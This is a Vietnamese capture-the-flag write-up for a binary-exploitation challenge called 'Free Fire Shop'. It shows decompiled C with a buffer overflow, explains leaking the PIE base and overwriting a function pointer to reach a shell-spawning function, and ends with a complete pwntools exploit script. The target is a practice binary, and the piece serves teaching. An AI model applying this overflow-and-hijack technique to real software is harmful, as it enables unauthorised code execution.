# Free Fire Shop---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài Free Fire Shop cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Mình chỉ sẽ show những đoạn code nào có lỗi thôi

```C
__int64 change_desc()
{
  if ( active_gun )
  {
    printf("\n[+] Current Inscription: \"%s\"\n", (const char *)(active_gun + 48));
    printf("Enter new inscription > ");
    read(0, (void *)(active_gun + 48), 0x58uLL);          // BOF
    return 0LL;
  }
  else
  {
    puts("\n[-] Please equip a weapon first.");
    return 1LL;
  }
}
```

```C
__int64 shoot()
{
  if ( active_gun )
  {
    (*(void (**)(void))(active_gun + 40))();
    return 0LL;
  }
  else
  {
    puts("\n[-] Equip your weapon first!");
    return 1LL;
  }
}
```

```C
int Meow_power()
{
  puts(asc_2180);
  return system("/bin/sh");
}
```

Giờ mình sẽ dựng 1 struct để các bạn có thể hình dung **BOF** chỗ nào

```C
struct inventory{
      char name_gun[24];
      int32_t Price;
      int32_t ATK;
      void (*func)(void);
      char Description[80];
};

inventory inventory[9];
```

Ở phần `Description` chỉ cho nhập có 80 mà `change_desc()` lại cho sửa tận 88, đây là lỗi **BOF**. Tiếp theo là `inventory` có tận 9 chỗ, ở vị trí thứ 9 thì ngay dưới nó là `active_gun`. Khi ta chọn menu `chose_gun()` thì nó sẽ gán vị trí `inventory[]` cho `active_gun`. Còn menu `change_gun()` thì sẽ thay đổi `active_gun` thành `inventory[]` khác ta chọn.

Như các bạn đọc ở phần code `shoot()`, nó sẽ lấy vị trí hiện tại của `active_gun + 40` để thực thi hàm. Nếu chúng ta không làm gì thì vị trí đó sẽ là `void (*func)(void);`

<img width="1123" height="468" alt="image" src="https://github.com/user-attachments/assets/e13d14bf-6359-4754-82c1-3d40a3af5f91" />

Tận dụng lỗi **BOF** đó ta sẽ sửa vị trí `void (*func)(void);` thành `Meow_power()`. Tiếp theo là ta sẽ `change_gun()` để biến `active_gun` trỏ vào chỗ khác rồi mới quay lại `inventory` mà mình sửa để giúp cho `active_gun` được sạch sẽ.

## 2. Cách thực thi

Đầu tiên là ta cần leak được **PIE**, thì cách leak cũng khá dễ. Ở `change_desc` nó có chỗ `printf("\n[+] Current Inscription: \"%s\"\n", (const char *)(active_gun + 48));`, tức là in `char Description[80];` đến khi nào gặp byte null thì thôi. Mà dưới đó là `active_gun` nên ta chỉ cần ghi đủ 80 byte vào là leak được **PIE**

```Python
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'0')

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', b'A' * 0x50)

p.sendlineafter(b'> ', b'4')
p.recvuntil(b'A' * 0x50)
leak_pie = u64(p.recv(6) + b'\x00\x00')
pie = leak_pie - 0x47c0
log.success(f'PIE : {hex(pie)}')
p.sendafter(b'> ', b'A' * 0x50 + p64(pie + 0x47b8))
```

Sau đó là ta sẽ thay đổi con trỏ của `active_gun` thành ngay vị trí `void (*func)(void);`. Bởi vì nó ghi vào vị trí `active_gun + 48` nên nhớ tính toán sao cho ghi đúng vào vị trí `void (*func)(void);`.

<img width="1041" height="437" alt="image" src="https://github.com/user-attachments/assets/87145c8f-0087-4d2c-bf88-5b0ec6119202" />

Sau đó là ta sẽ tiến thành sửa nó

```Python
p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', p64(pie + 0x13fe))
```

<img width="1143" height="645" alt="image" src="https://github.com/user-attachments/assets/f7a88b29-ac87-43f1-8bb5-f418ee650116" />

Như các bạn thấy thì hiện tại `active_gun` khá là bẩn, nếu muốn xài `shoot()` thì ta cần phải sửa lại `active_gun` sao cho `active_gun + 40` bằng `void (*func)(void);`. Ta sẽ thực hiện 1 loạt thao tác cực kì phức tạp đó là đổi sang `inventory[0]` rồi đổi lại thành `inventory[9]` là xong.

<img width="1135" height="450" alt="image" src="https://github.com/user-attachments/assets/23320d01-07dc-4ee4-992c-e82d63c18c5f" />

Vậy là xong, giờ chỉ cần ban phát dân chủ cho mấy anh B là get shell ngay 🐧

<img width="1470" height="980" alt="image" src="https://github.com/user-attachments/assets/56cd6398-4127-4a6e-bca2-86f32787922d" />

## 3. Exploit

```Python
from pwn import *

p = process('./freefire')
# p = remote('62.171.183.36', 30013)

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'> ', b'0')
p.sendlineafter(b'> ', b'0')

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', b'A' * 0x50)

p.sendlineafter(b'> ', b'4')
p.recvuntil(b'A' * 0x50)
leak_pie = u64(p.recv(6) + b'\x00\x00')
pie = leak_pie - 0x47c0
log.success(f'PIE : {hex(pie)}')
p.sendafter(b'> ', b'A' * 0x50 + p64(pie + 0x47b8))

p.sendlineafter(b'> ', b'4')
p.sendafter(b'> ', p64(pie + 0x13fe))

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'0')

p.sendlineafter(b'> ', b'5')
p.sendlineafter(b'> ', b'9')

p.sendlineafter(b'> ', b'6')

p.interactive()
```
